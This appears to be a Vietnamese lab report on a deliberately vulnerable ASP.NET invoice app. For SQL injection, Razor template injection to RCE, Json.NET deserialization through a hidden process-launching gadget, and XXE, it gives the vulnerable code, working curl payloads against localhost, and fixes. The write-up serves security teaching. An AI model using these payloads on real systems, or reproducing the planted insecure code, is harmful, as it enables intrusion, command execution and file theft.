# Task 1 Report - InvoiceHub ASP.NET Vulnerability Lab

## 1. Mô tả trang web

**InvoiceHub** là ứng dụng web ASP.NET Core giả lập hệ thống quản lý hóa đơn nội bộ cho bộ phận kế toán/accounts payable. Ứng dụng dùng SQLite để lưu danh sách hóa đơn, cho phép tạo hóa đơn mới, tìm kiếm hóa đơn, render mẫu email nhắc thanh toán, import workflow xử lý hóa đơn từ hệ thống khác, và import hóa đơn XML từ nhà cung cấp.

Ứng dụng chạy tại:

```text
http://localhost:8080
```

### Các chức năng chính

**Dashboard - `/`**

Trang tổng quan của hệ thống. Trang này hiển thị:

- Tổng số hóa đơn.
- Số hóa đơn đang pending.
- Tổng số tiền chưa thanh toán.
- Bảng danh sách hóa đơn gần đây.
- Form tạo hóa đơn mới.
- Link tới các chức năng search, template, workflow import, XML import.

**Tạo hóa đơn - `POST /invoices`**

Người dùng nhập:

- Vendor.
- Invoice number.
- Amount.
- Notes.

Sau khi submit, app gọi `InvoiceStore.AddInvoice(...)` để ghi hóa đơn mới vào SQLite.

**Tìm kiếm hóa đơn - `/search`**

Người dùng tìm hóa đơn theo vendor, invoice number, status hoặc notes. Chức năng này truy vấn bảng `Invoices` trong database.

**Payment reminder template - `/templates/reminder`**

Dùng để preview mẫu email nhắc thanh toán. Ví dụ template hợp lệ:

```razor
Hello @Model.Vendor, invoice @Model.InvoiceNumber for $@Model.Amount is due.
```

App render Razor template với data của invoice/reminder.

**Workflow import - `/workflows/import`**

Giả lập việc import batch workflow từ hệ thống khác. Package bình thường là JSON data:

```json
{
  "batchId": "batch-normal",
  "sourceSystem": "supplier-portal",
  "steps": [
    {
      "invoiceNumber": "INV-2026-1001",
      "status": "Approved",
      "comment": "Approved by AP lead"
    }
  ],
  "metadata": {
    "importedBy": "ap-bot",
    "priority": "normal"
  }
}
```

App đọc package, update status cho invoice trong database, và hiển thị kết quả import.

**Supplier e-invoice XML import - `/invoices/xml`**

Giả lập nhà cung cấp gửi hóa đơn dạng XML:

```xml
<invoice>
  <vendor>Contoso Paper</vendor>
  <number>INV-XML-7781</number>
  <amount>920.00</amount>
  <notes>Imported from supplier portal</notes>
</invoice>
```

Sau khi import, app parse XML, tạo invoice mới trong database, và dashboard sẽ tăng total invoices.

## 2. Cấu trúc source code

```text
Program.cs                         Route và HTML rendering
InventoryPortal.csproj             Cấu hình project và package
Data/InvoiceStore.cs               Kết nối SQLite, tạo bảng, query, insert, update
Services/InvoiceTemplateRenderer.cs Render Razor template
Services/WorkflowPackageReader.cs  Deserialize workflow package
Models/WorkflowImportPackage.cs    DTO package workflow
Models/WorkflowStep.cs             DTO step update invoice
Diagnostics/DiagnosticProbe.cs     Gadget ẩn cho deserialization lab
wwwroot/styles.css                 CSS giao diện
pocs/run_all.sh                    Script chạy tất cả PoC
POC.md                             Lệnh exploit ngắn gọn
WRITEUP.md                         Writeup chi tiết
```

## 3. Database

Ứng dụng dùng SQLite thông qua `Microsoft.Data.Sqlite`.

Database được tạo trong:

```text
App_Data/invoices.db
```

Bảng chính:

```sql
CREATE TABLE IF NOT EXISTS Invoices (
    Id INTEGER PRIMARY KEY AUTOINCREMENT,
    Vendor TEXT NOT NULL,
    InvoiceNumber TEXT NOT NULL,
    Amount REAL NOT NULL,
    Status TEXT NOT NULL,
    Notes TEXT NOT NULL,
    CreatedAt TEXT NOT NULL
);
```

Ứng dụng seed sẵn một số invoice mẫu như:

- `Acme Logistics` - `INV-2026-1001`
- `Globex Office` - `INV-2026-1002`
- `Contoso Paper` - `INV-2026-1003`

## 4. Bug 1 - SQL Injection

### Vị trí

- Endpoint: `GET /search?q=...`
- File: `Data/InvoiceStore.cs`
- Method: `SearchInvoices`

### Root cause

Input `query` của user được nối trực tiếp vào câu SQL:

```csharp
command.CommandText = $"""
SELECT Id, Vendor, InvoiceNumber, Amount, Status, Notes, CreatedAt
FROM Invoices
WHERE Vendor LIKE '%{query}%'
   OR InvoiceNumber LIKE '%{query}%'
   OR Status LIKE '%{query}%'
   OR Notes LIKE '%{query}%'
ORDER BY Id DESC
""";
```

Do không dùng parameterized query, attacker có thể chèn SQL vào tham số `q`.

### Exploit

```bash
curl -sS -G http://localhost:8080/search \
  --data-urlencode "q=' OR '1'='1"
```

### Impact

Attacker có thể bypass điều kiện search và đọc dữ liệu invoice ngoài ý muốn. Tuy query hiện tại chỉ là SELECT, đây vẫn là lỗi SQL injection trên database layer.

### Khắc phục

Dùng parameterized query:

```csharp
command.CommandText = """
SELECT Id, Vendor, InvoiceNumber, Amount, Status, Notes, CreatedAt
FROM Invoices
WHERE Vendor LIKE $q
   OR InvoiceNumber LIKE $q
   OR Status LIKE $q
   OR Notes LIKE $q
ORDER BY Id DESC
""";
command.Parameters.AddWithValue("$q", $"%{query}%");
```

## 5. Bug 2 - Razor SSTI to RCE

### Vị trí

- Endpoint: `POST /templates/reminder`
- File: `Services/InvoiceTemplateRenderer.cs`

### Root cause

App compile và render Razor template do user nhập:

```csharp
private readonly RazorLightEngine _engine = new RazorLightEngineBuilder()
    .UseMemoryCachingProvider()
    .Build();

public Task<string> Render(string template, ReminderTemplateModel model)
{
    return _engine.CompileRenderStringAsync($"reminder-{Guid.NewGuid():N}", template, model);
}
```

Razor template thực chất là C# code. Nếu template đến từ user không tin cậy, attacker có thể gọi các .NET API như `System.IO.File` hoặc `System.Diagnostics.Process`.

### Exploit đọc file

```bash
curl -sS -X POST http://localhost:8080/templates/reminder \
  --data-urlencode 'vendor=Northwind Supplies' \
  --data-urlencode 'invoiceNumber=INV-2026-1042' \
  --data-urlencode 'amount=1840.50' \
  --data-urlencode 'template=@(System.IO.File.ReadAllText("/app/App_Data/company-secret.txt"))'
```

### Exploit RCE

```bash
curl -sS -X POST http://localhost:8080/templates/reminder \
  --data-urlencode 'vendor=Northwind Supplies' \
  --data-urlencode 'invoiceNumber=INV-2026-1042' \
  --data-urlencode 'amount=1840.50' \
  --data-urlencode 'template=@{var psi=new System.Diagnostics.ProcessStartInfo("/bin/sh");psi.ArgumentList.Add("-c");psi.ArgumentList.Add("id && uname -a");psi.RedirectStandardOutput=true;psi.UseShellExecute=false;var p=System.Diagnostics.Process.Start(psi);var o=p.StandardOutput.ReadToEnd();}@o'
```

### Impact

Attacker có thể đọc file trên server và thực thi lệnh OS với quyền của web process.

### Khắc phục

- Không compile/render Razor template do user nhập.
- Chỉ dùng Razor cho view/template trusted của developer.
- Nếu cần template cho user, dùng engine sandbox và allowlist biến như `Vendor`, `InvoiceNumber`, `Amount`.
- Không cho template truy cập .NET API nguy hiểm.

## 6. Bug 3 - Newtonsoft.Json Deserialization to Hidden Gadget RCE

### Vị trí

- Endpoint: `POST /workflows/import`
- File: `Services/WorkflowPackageReader.cs`
- Hidden sink: `Diagnostics/DiagnosticProbe.cs`

### Root cause

App deserialize workflow package bằng Json.NET với cấu hình nguy hiểm:

```csharp
private static readonly JsonSerializerSettings SerializerSettings = new()
{
    TypeNameHandling = TypeNameHandling.All
};

var import = JsonConvert.DeserializeObject<WorkflowImportPackage>(package, SerializerSettings);
```

DTO nhìn như data bình thường, nhưng có field `Metadata` kiểu `object`:

```csharp
public sealed class WorkflowImportPackage
{
    public string BatchId { get; set; } = "";
    public string SourceSystem { get; set; } = "";
    public List<WorkflowStep> Steps { get; set; } = [];
    public object? Metadata { get; set; }
}
```

Vì `TypeNameHandling.All` được bật, attacker có thể chèn `$type` vào `metadata` để Json.NET khởi tạo class khác.

Hidden gadget:

```csharp
[OnDeserialized]
private void OnDeserialized(StreamingContext context)
{
    ...
    using var process = Process.Start(startInfo);
}
```

### Exploit

```bash
curl -sS -X POST http://localhost:8080/workflows/import \
  --data-urlencode 'package={
    "batchId": "batch-rce",
    "sourceSystem": "supplier-portal",
    "steps": [
      {
        "invoiceNumber": "INV-2026-1001",
        "status": "Approved",
        "comment": "Imported before metadata processing"
      }
    ],
    "metadata": {
      "$type": "InventoryPortal.Diagnostics.DiagnosticProbe, InventoryPortal",
      "Name": "connectivity-check",
      "Command": "/bin/sh",
      "Arguments": "-c \"id && uname -a\""
    }
  }'
```

### Impact

RCE xảy ra trong quá trình deserialization, trước khi logic workflow bình thường hoàn tất. Đây là dạng bug nguy hiểm vì endpoint trông có vẻ chỉ deserialize data package bình thường.

### Khắc phục

- Không dùng `TypeNameHandling.All` với JSON không tin cậy.
- Không dùng field `object` trong DTO nhận input user.
- Deserialize vào DTO có schema rõ ràng.
- Nếu bắt buộc cần polymorphic JSON, dùng allowlist binder nghiêm ngặt.
- Không đặt side effect nguy hiểm trong `[OnDeserialized]`.

## 7. Bug 4 - XXE

### Vị trí

- Endpoint: `POST /invoices/xml`
- File: `Program.cs`

### Root cause

XML parser cho phép DTD và external entity:

```csharp
var settings = new XmlReaderSettings
{
    DtdProcessing = DtdProcessing.Parse,
    XmlResolver = new XmlUrlResolver()
};

using var reader = XmlReader.Create(new StringReader(xml), settings);
var document = new XmlDocument
{
    XmlResolver = new XmlUrlResolver()
};
document.Load(reader);
```

Khi attacker gửi XML có external entity, parser sẽ resolve entity và đọc file local.

### Exploit

```bash
curl -sS -X POST http://localhost:8080/invoices/xml \
  --data-urlencode 'invoiceXml=<?xml version="1.0"?><!DOCTYPE invoice [<!ENTITY local SYSTEM "file:///app/App_Data/company-secret.txt">]><invoice><vendor>&local;</vendor><number>INV-XXE-1</number><amount>1.00</amount><notes>test</notes></invoice>'
```

### Impact

Attacker có thể đọc file trên server. Trong app này, entity được resolve vào field `vendor`, sau đó invoice mới được tạo trong database. Dashboard sẽ tăng total invoices và vendor có thể chứa nội dung file bị đọc.

### Khắc phục

Tắt DTD và external resolver:

```csharp
var settings = new XmlReaderSettings
{
    DtdProcessing = DtdProcessing.Prohibit,
    XmlResolver = null
};

var document = new XmlDocument
{
    XmlResolver = null
};
```

Ngoài ra nên validate XML bằng schema rõ ràng trước khi lưu vào database.

## 8. Cách kiểm thử

Build và chạy app:

```bash
docker build -t invoicehub .
docker run --rm -p 8080:8080 invoicehub
```

Chạy tất cả PoC:

```bash
./pocs/run_all.sh
```

Kết quả mong đợi:

- SQLi trả về các invoice seeded.
- Razor SSTI đọc được env/file và RCE.
- Deserialization RCE in ra `uid=` và `Linux`.
- XXE đọc được `company-secret.txt` và tạo invoice mới.
